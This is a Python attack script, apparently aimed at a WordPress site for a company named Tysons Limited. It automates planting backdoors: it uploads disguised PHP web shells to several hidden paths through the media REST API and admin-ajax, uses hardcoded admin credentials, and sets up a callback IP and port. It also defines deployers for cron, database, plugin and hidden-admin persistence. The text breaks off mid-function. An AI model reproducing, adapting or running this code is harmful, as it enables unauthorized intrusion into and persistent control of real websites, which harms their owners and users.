#!/usr/bin/env python3
"""
Tysons Limited - Complete Multi-Shell Backdoor System
Combines all backdoor types with redundancy
"""

import requests
import json
import time
import base64
import hashlib
import socket
import subprocess
import threading
import os
import sys
import random
from datetime import datetime
from urllib.parse import urljoin, quote
import zipfile
import io

class UltimateBackdoorSystem:
    def __init__(self, target_url, ip, port):
        self.target = target_url
        self.ip = ip
        self.port = port
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate, br',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1'
        })
        
        # Configuration
        self.config = {
            'encryption_key': hashlib.sha256(b"TysonsLimited2024Backdoor").hexdigest(),
            'timeout': 5,
            'max_retries': 3,
            'sleep_interval': 300,
            'backdoor_version': '2.0.0',
            'contact_ip': ip,
            'contact_port': port,
            'hidden_admin': 'system_administrator',
            'hidden_admin_pass': hashlib.md5(b"TysonsAdmin2024").hexdigest()
        }
        
        self.backdoors = []
        self.activated = False
        self.threads = []
        
    def log(self, message):
        """Log backdoor activity"""
        timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        print(f"[{timestamp}] {message}")
        with open('backdoor_deploy.log', 'a') as f:
            f.write(f"[{timestamp}] {message}\n")
    
    def deploy_all_backdoors(self):
        """Deploy all backdoor types"""
        
        self.log("="*70)
        self.log("🎯 Tysons Limited - Deploying Multi-Shell Backdoor System")
        self.log("="*70)
        self.log(f"Target: {self.target}")
        self.log(f"Contact: {self.ip}:{self.port}")
        self.log(f"Encryption Key: {self.config['encryption_key'][:16]}...")
        self.log("="*70)
        
        # Deploy backdoors in sequence
        backdoor_deployers = [
            ('Web Shells', self.deploy_web_shells),
            ('File System', self.deploy_file_system),
            ('Database', self.deploy_database_backdoors),
            ('Cron Jobs', self.deploy_cron_jobs),
            ('Plugin/Theme', self.deploy_plugin_theme),
            ('Hidden Admin', self.create_hidden_admin),
        ]
        
        for name, deployer in backdoor_deployers:
            self.log(f"\n[+] Deploying {name}...")
            try:
                result = deployer()
                self.log(f"    [+] {name} deployed: {len(result)} backdoors")
                self.backdoors.extend(result)
            except Exception as e:
                self.log(f"    [-] {name} failed: {e}")
            
            time.sleep(2)
        
        # Generate summary
        self.generate_summary()
        
        # Activate backdoors
        self.activate_backdoors()
        
        return self.backdoors
    
    def deploy_web_shells(self):
        """Deploy web shell backdoors"""
        deployed = []
        
        # Create multiple web shell variants
        shells = self.create_web_shells()
        
        for shell_type, shell_code in shells.items():
            filename = f".{shell_type}_{hashlib.md5(str(time.time()).encode()).hexdigest()[:8]}.php"
            
            # Multiple paths
            paths = [
                f"/wp-content/uploads/{filename}",
                f"/wp-content/themes/listivo/{filename}",
                f"/wp-content/plugins/{filename}",
                f"/wp-includes/{filename}",
                f"/{filename}",
            ]
            
            for path in paths:
                try:
                    # Upload via REST API
                    files = {'file': (filename, shell_code, 'image/jpeg')}
                    response = self.session.post(
                        f"{self.target}/wp-json/wp/v2/media",
                        files=files,
                        timeout=self.config['timeout']
                    )
                    
                    if response.status_code in [200, 201]:
                        data = response.json()
                        shell_url = data.get('source_url')
                        deployed.append({
                            'type': 'web_shell',
                            'subtype': shell_type,
                            'url': shell_url,
                            'path': path,
                            'status': 'active',
                            'filename': filename
                        })
                        self.log(f"    [+] Web shell {shell_type}: {shell_url}")
                        
                except Exception as e:
                    self.log(f"    [-] Failed {shell_type} via REST: {e}")
                
                # Try admin upload
                try:
                    auth = ('esanya', 'password')
                    response = self.session.post(
                        f"{self.target}/wp-admin/admin-ajax.php?action=upload",
                        files={'file': (filename, shell_code, 'image/jpeg')},
                        auth=auth,
                        timeout=self.config['timeout']
                    )
                    
                    if response.status_code == 200:
                        shell_url = f"{self.target}/wp-content/uploads/{filename}"
                        deployed.append({
                            'type': 'web_shell',
                            'subtype': shell_type,
                            'url': shell_url,
                            'path': path,
                            'status': 'active',
                            'filename': filename
                        })
                        self.log(f"    [+] Web shell {shell_type} via admin
